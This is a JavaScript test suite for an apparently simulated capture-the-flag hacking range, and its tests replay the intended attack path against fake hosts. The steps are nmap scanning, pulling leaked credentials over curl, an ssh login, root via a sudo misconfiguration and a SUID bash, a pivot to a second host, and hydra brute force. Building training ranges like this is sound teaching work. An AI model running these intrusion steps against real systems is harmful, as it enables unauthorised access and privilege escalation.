import { test } from 'node:test';
import assert from 'node:assert';
import { createNet, FLAGS, NETWORK } from '../js/range.js';

// Plays commands in order. A line can be [command, expectedPasswordPrompt?].
function session() {
  const net = createNet();
  const run = (line) => net.exec(line);
  return { net, run };
}

test('the full intended attack path captures every flag', () => {
  const { net, run } = session();
  // 1. Discover the network from the attack box.
  assert.match(run('nmap -sn 10.10.10.0/24').out, /10\.10\.10\.5[\s\S]*10\.10\.10\.8/);
  // 2. Scan web01 and find the website.
  assert.match(run('nmap 10.10.10.5').out, /80\/tcp\s+open\s+http/);
  assert.match(run('curl http://10.10.10.5/robots.txt').out, /Disallow: \/backup\//);
  assert.match(run('curl http://10.10.10.5/backup/').out, /creds\.txt/);
  const creds = run('curl http://10.10.10.5/backup/creds.txt').out;
  assert.match(creds, /webadmin:B4king-s3cr3t!/);
  // 3. Log in to web01 over ssh (a password is then asked for).
  assert.equal(run('ssh webadmin@10.10.10.5').ask, true);
  assert.match(net.prompt(), /webadmin@10\.10\.10\.5's password:/);
  assert(net.masked());
  assert.match(run('B4king-s3cr3t!').out, /Welcome to web01/);
  assert.equal(net.atHost(), 'web01');
  // 4. Read the user flag, then become root with the sudo misconfig.
  assert.match(run('cat user.txt').out, /TCC\{/);
  assert.match(run('sudo -l').out, /\/usr\/bin\/cat/);
  const root1 = run('sudo cat /root/root.txt').out;
  assert.match(root1, /TCC\{sudo_cat/);
  assert.match(root1, /Ch0c0-db-2024/); // leaks db01 creds
  // 5. Pivot to db01.
  run('exit');
  assert.equal(net.atHost(), 'kali');
  assert.equal(run('ssh dba@10.10.10.8').ask, true);
  assert.match(run('Ch0c0-db-2024').out, /Welcome to db01/);
  assert.match(run('cat user.txt').out, /TCC\{/);
  // 6. Find the SUID bash and use it to get root.
  assert.match(run('find / -perm -4000 2>/dev/null').out, /bash/);
  assert.match(run('bash -p').out, /root shell/);
  assert.equal(run('whoami').out, 'root');
  assert.match(run('cat /root/root.txt').out, /TCC\{suid/);
  // Every flag found.
  assert.deepEqual([...net.captured()].sort(), FLAGS.map((f) => f.id).sort());
});

test('wrong passwords and locked files are refused', () => {
  const { net, run } = session();
  run('ssh webadmin@10.10.10.5');
  assert.match(run('wrong-password').out, /Permission denied/);
  assert.equal(net.atHost(), 'kali'); // still on your own box
  // Cannot read root files or ssh to a closed port.
  run('ssh webadmin@10.10.10.5'); run('B4king-s3cr3t!');
  assert.match(run('cat /root/root.txt').out, /Permission denied/);
  assert.match(run('sudo cat /root/root.txt').out, /TCC\{sudo_cat/); // the one allowed sudo command does work
});

test('brute force with hydra is an alternative way in', () => {
  const { net, run } = session();
  const out = run('hydra -l webadmin -P wordlist.txt ssh://10.10.10.5').out;
  assert.match(out, /login: webadmin\s+password: B4king-s3cr3t!/);
  // A user whose password is not in the list is not found.
  assert.match(run('hydra -l dba -P wordlist.txt ssh://10.10.10.8').out, /0 valid passwords/);
});

test('you cannot scan or reach machines that are not there', () => {
  const { run } = session();
  assert.match(run('nmap 10.10.10.99').out, /seems down/);
  assert.match(run('ssh root@10.10.10.99').out, /Connection refused/);
  assert.match(run('curl http://10.10.10.8/').out, /no web server/);
});

test('every flag string is unique and present on a machine', () => {
  const blob = JSON.stringify(NETWORK);
  for (const f of FLAGS) assert(blob.includes(f.value), `${f.id} is not on any machine`);
  assert.equal(new Set(FLAGS.map((f) => f.value)).size, FLAGS.length);
});
